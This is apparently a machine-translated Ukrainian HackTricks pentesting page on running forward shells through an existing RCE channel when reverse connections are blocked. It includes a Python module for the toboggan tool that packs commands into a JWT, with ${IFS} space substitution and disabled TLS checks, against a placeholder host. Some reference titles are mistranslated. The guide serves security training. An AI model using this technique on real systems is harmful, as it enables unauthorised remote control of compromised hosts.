# <span class="translation-source-anchor" id="forward-shells-over-an-existing-rce-channel"></span>Переспрямування оболонки через наявний канал RCE

{{#include ../banners/hacktricks-training.md}}


Якщо доступний RCE, але зворотне підключення оболонки блокується брандмауером, NAT або фільтрацією вихідного трафіку, оболонка з прямим підключенням через канал RCE може забезпечити напівінтерактивний сеанс.<sup>[[1]](#references)</sup>

Для цього рекомендується інструмент [toboggan](https://github.com/n3rada/toboggan.git), який перетворює примітив виконання команд на інтерактивний сеанс.<sup>[[1]](#references)</sup>

Щоб скористатися toboggan, створіть модуль Python, адаптований до контексту RCE цільової системи; інтерфейс модуля очікує функцію `execute(command, timeout)`, яка повертає результат виконання команди.<sup>[[1]](#references)</sup> Наприклад, модуль `nix.py` може мати таку структуру:

```python3
import jwt
import httpx

def execute(command: str, timeout: float = None) -> str:
    # Generate JWT Token embedding the command, using space-to-${IFS} substitution for command execution
    token = jwt.encode(
        {"cmd": command.replace(" ", "${IFS}")}, "!rLsQaHs#*&L7%F24zEUnWZ8AeMu7^", algorithm="HS256"
    )

    response = httpx.get(
        url="https://vulnerable.io:3200",
        headers={"Authorization": f"Bearer {token}"},
        timeout=timeout,
        # ||BURP||
        verify=False,
    )

    # Check if the request was successful
    response.raise_for_status()

    return response.text
```

Запустіть модуль за допомогою поточного формату командного рядка toboggan:<sup>[[1]](#references)</sup>

```shell
toboggan nix.py
```

Це запустить інтерактивний сеанс. Для вбудованого бекенду Burp Suite використовуйте `toboggan --request burp_request.xml`; для бекенду-обгортки команд використовуйте `toboggan --exec-wrapper '<command_template>'`.<sup>[[1]](#references)</sup>

Інший варіант — реалізація оболонки з прямим підключенням від `IppSec` [**https://github.com/IppSec/forward-shell**](https://github.com/IppSec/forward-shell).<sup>[[2]](#references)</sup>

Потрібно змінити такі частини:<sup>[[2]](#references)</sup>

- URL вразливого хоста
- Префікс і суфікс вашого корисного навантаження (якщо є)
- Спосіб надсилання корисного навантаження (заголовки? дані? додаткова інформація?)

Після цього можна **надсилати команди** або скористатися командою **`upgrade`** , щоб отримати повноцінний PTY; реалізація опитує результат приблизно кожні 1,3 секунди.<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [кататися на санчатах](https://github.com/n3rada/toboggan)
- [2] [оболонка зворотного підключення](https://github.com/IppSec/forward-shell)

{{#include ../banners/hacktricks-training.md}}
